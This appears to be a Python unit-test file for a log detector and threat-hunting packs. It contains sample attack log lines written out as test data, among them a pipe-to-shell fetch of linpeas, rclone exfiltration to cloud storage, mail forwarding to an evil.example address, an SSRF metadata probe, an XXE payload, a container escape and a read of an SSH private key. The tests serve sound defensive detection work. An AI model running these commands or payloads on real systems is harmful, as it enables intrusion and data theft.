"""New attack patterns for Log Analysis (detector line rules) and Threat Hunting (hunt packs)."""
import re
import sys
import unittest
from pathlib import Path
from urllib.parse import unquote_plus

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import detector  # noqa: E402
import hunt  # noqa: E402
import knowledge  # noqa: E402
import rules  # noqa: E402

POSITIVE = {
    "web_ssrf": '203.0.113.5 - - [11/Oct/2026:02:00:00 +0000] "GET /fetch?url=http://169.254.169.254/latest/meta-data/iam HTTP/1.1" 200 12',
    "web_xxe": '<?xml version="1.0"?><!DOCTYPE x [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>',
    "web_ssti": '203.0.113.5 - - [11/Oct/2026:02:00:00 +0000] "GET /hello?name={{7*7}} HTTP/1.1" 200 5',
    "web_cve_probe": '198.51.100.7 - - [11/Oct/2026:02:00:00 +0000] "GET /remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession HTTP/1.1" 404 0',
    "web_upload_script": '203.0.113.9 - - [11/Oct/2026:02:00:00 +0000] "POST /wp-content/uploads/2026/10/x.php HTTP/1.1" 200 33',
    "web_wp_login": '203.0.113.9 - - [11/Oct/2026:02:00:00 +0000] "POST /xmlrpc.php HTTP/1.1" 200 403',
    "ad_recon": 'EventID=4688 CommandLine="net group "Domain Admins" /domain" User=bob',
    "remote_exec": 'EventID=4688 CommandLine="wmic /node:10.0.0.5 process call create cmd.exe" User=bob',
    "rmm_tool": 'EventID=4688 NewProcessName=C:\\Users\\bob\\Downloads\\AnyDesk.exe',
    "run_key": 'cmd: reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d C:\\Users\\Public\\u.exe',
    "office_shell": 'Sysmon 1 ParentImage=C:\\Program Files\\Microsoft Office\\WINWORD.EXE Image=C:\\Windows\\System32\\cmd.exe',
    "ransom_note": 'Sysmon 11 TargetFilename=C:\\Users\\bob\\Desktop\\HOW_TO_DECRYPT.txt',
    "service_stop": 'EventID=4688 CommandLine="net stop "Veeam Backup Service" /y"',
    "browser_creds": 'Sysmon 10 TargetFilename=C:\\Users\\bob\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data',
    "kerberos_preauth": '2026-10-11T02:00:00Z DC01 EventID=4771 TargetUserName=alice IpAddress=10.0.0.9',
    "gpo_change": 'EventID=5136 ObjectClass=groupPolicyContainer ObjectDN=CN={31B2F340},CN=Policies,CN=System',
    "defender_detect": '2026-10-11T02:00:00Z WS01 Microsoft-Windows-Windows Defender EventID=1116 Threat=Trojan:Win32/Agent',
    "mfa_fatigue": '2026-10-11T02:00:00Z signin user=alice@corp.example result="MFA denied; user declined the authentication"',
    "mail_rule": '2026-10-11T02:00:00Z exchange Operation=New-InboxRule user=alice ForwardTo=x@evil.example',
    "cloud_exfil": 'bash: rclone copy /srv/finance mega:backup --transfers 8',
    "tor_use": 'proxy CONNECT duskgytldkxiuqc6.onion:443 user=bob',
    "linux_privesc": 'Oct 11 02:00:00 web bash[1]: user www-data ran: curl -s http://x/linpeas.sh | sh',
    "rootkit": 'Oct 11 02:00:00 web sudo: root : COMMAND=/sbin/insmod /tmp/.x/diamorphine.ko',
    "container_escape": 'Oct 11 02:00:00 k8s bash[2]: docker run -it --privileged -v /:/host alpine chroot /host',
    "cred_files": 'Oct 11 02:00:00 web bash[3]: cat /home/ops/.ssh/id_rsa',
}
BENIGN = [
    '10.0.0.5 - - [11/Oct/2026:02:00:00 +0000] "GET /index.html HTTP/1.1" 200 5120 "-" "Mozilla/5.0"',
    '10.0.0.5 - - [11/Oct/2026:02:00:01 +0000] "POST /api/login HTTP/1.1" 200 88',
    '10.0.0.5 - - [11/Oct/2026:02:00:02 +0000] "GET /wp-content/uploads/2026/10/photo.jpg HTTP/1.1" 200 88',
    'Oct 11 02:00:00 web sshd[1]: Accepted publickey for ops from 10.0.0.9 port 51515 ssh2',
    'Oct 11 02:00:00 web CRON[2]: (root) CMD (run-parts /etc/cron.hourly)',
    'Oct 11 02:00:00 web systemd[1]: Started Daily apt upgrade and clean activities.',
    'EventID=4624 LogonType=3 TargetUserName=alice IpAddress=10.0.0.9 WorkstationName=WS01',
    'EventID=4688 NewProcessName=C:\\Windows\\System32\\svchost.exe CommandLine="svchost.exe -k netsvcs"',
    'EventID=4688 CommandLine="net use Z: \\\\fileserver\\share" User=alice',
    'EventID=4688 CommandLine="ipconfig /renew"',
    'The collateral damage was a literal lateral move by the monitor of the store',
    '2026-10-11T02:00:00Z signin user=alice result=success mfa=approved',
    '2026-10-11 02:00:00 firewall allow src=10.0.0.5 dst=142.250.0.1 dport=443 bytes_out=500121',
    'Oct 11 02:00:00 web sudo: ops : COMMAND=/usr/bin/systemctl restart nginx',
    'Oct 11 02:00:00 web bash[4]: cat /etc/hostname',
    'EventID=5136 ObjectClass=user ObjectDN=CN=alice,OU=Staff attribute=telephoneNumber',
]


def _hay(line):
    return (line + " " + unquote_plus(line)).lower()


class LinePatternTests(unittest.TestCase):
    def test_every_new_rule_fires_and_has_metadata(self):
        rx = {rid: r for rid, _t, _s, _m, r in detector.COMPILED}
        for rid, line in POSITIVE.items():
            self.assertIn(rid, rx, rid)
            self.assertTrue(rx[rid].search(_hay(line)), f"{rid} did not match: {line}")
            self.assertIn(rid, knowledge.KB)
            self.assertIn(rid, rules.LEGACY)

    def test_benign_lines_stay_quiet(self):
        new = set(POSITIVE)
        for line in BENIGN:
            hits = [rid for rid, _t, _s, _m, r in detector.COMPILED if rid in new and r.search(_hay(line))]
            self.assertEqual(hits, [], line)

    def test_findings_flow_through_analysis(self):
        a = detector.LogAnalyzer()
        for i, line in enumerate(POSITIVE.values(), 1):
            a.feed(line, i)
        self.assertTrue(set(POSITIVE) <= set(a.findings), set(POSITIVE) - set(a.findings))


class HuntPackTests(unittest.TestCase):
    def test_all_packs_compile_and_are_unique(self):
        ids = [p["id"] for p in hunt.PACKS]
        self.assertEqual(len(ids), len(set(ids)))
        self.assertGreaterEqual(len(ids), 55)
        for p in hunt.PACKS:
            self.assertTrue(re.match(r"T\d{4}", p["technique"]), p["id"])
            if "query" in p:
                hunt.compile_query(p["query"])


if __name__ == "__main__":
    unittest.main()
